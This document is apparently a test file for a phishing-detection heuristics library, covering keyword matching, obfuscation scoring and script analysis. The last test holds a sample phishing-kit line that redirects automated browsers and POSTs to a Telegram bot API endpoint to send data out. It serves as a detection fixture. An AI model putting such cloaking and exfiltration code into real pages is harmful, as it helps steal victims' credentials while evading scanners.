import assert from 'node:assert/strict';
import { test } from 'node:test';
import { analyzeScript, findKeywords, findKeywordsOutside, findPhrases, normalizeText, shannonEntropy } from '../src/shared/heuristics.ts';

test('normalizeText removes zero-width characters used to split keywords', () => {
  assert.equal(normalizeText('Mi\u200bcro\u200dsoft  Sign\nIn'), 'microsoft sign in');
});

test('findKeywords matches whole words only', () => {
  assert.deepEqual(findKeywords('Sign in to Office 365', ['office 365', 'outlook']), ['office 365']);
  assert.deepEqual(findKeywords('outlookish', ['outlook']), []);
});

test('findKeywordsOutside ignores a name that is only in buttons', () => {
  const words = ['microsoft', 'office 365'];
  const find = (text: string, ...buttons: string[]) => findKeywordsOutside(text, buttons, words);
  assert.deepEqual(find('Log in or continue with Microsoft', 'continue with microsoft'), []);
  assert.deepEqual(find('Microsoft Microsoft', 'microsoft', 'microsoft'), []);
  assert.deepEqual(find('Microsoft Log in with Microsoft', 'log in with microsoft'), ['microsoft']);
  assert.deepEqual(find('Microsoft login Microsoft', 'microsoft'), ['microsoft']);
  // Buttons without the name cannot cut it out of a heading.
  assert.deepEqual(find('Office 365 and Microsoft', 'office', 'm', 'and', 'micro'), words);
});

test('findPhrases is case insensitive', () => {
  assert.deepEqual(findPhrases('Your SESSION HAS EXPIRED, please log in', ['your session has expired']), [
    'your session has expired',
  ]);
});

test('entropy of a constant string is 0', () => {
  assert.equal(shannonEntropy('aaaa'), 0);
  assert.ok(shannonEntropy('abcdefgh') > 2.9);
});

test('plain code is not flagged as obfuscated', () => {
  const r = analyzeScript('function add(a, b) { return a + b; }\nconsole.log(add(1, 2));');
  assert.equal(r.obfuscationScore, 0);
  assert.deepEqual(r.antiBot, []);
});

test('obfuscator.io style code is flagged', () => {
  const ids = Array.from({ length: 30 }, (_, i) => `_0x${(0x1a2b + i).toString(16)}`);
  const code =
    `var ${ids.join('=1,')}=1;` +
    'var s="' + '\\x61\\x62'.repeat(40) + '";' +
    'eval(atob("YWxlcnQoMSk="));' +
    'String.fromCharCode(104);atob("aGk=");';
  const r = analyzeScript(code);
  assert.ok(r.obfuscationScore >= 0.6, `score ${r.obfuscationScore}`);
});

test('anti-bot checks and exfiltration endpoints are reported', () => {
  const r = analyzeScript(
    'if (navigator.webdriver || navigator.plugins.length == 0) location = "https://bing.com";' +
      'fetch("https://api.telegram.org/bot123:abc/sendMessage", {method: "POST"});',
  );
  assert.ok(r.antiBot.includes('navigator.webdriver'));
  assert.ok(r.antiBot.includes('plugins/mimeTypes check'));
  assert.ok(r.exfiltration.includes('telegram bot api'));
});
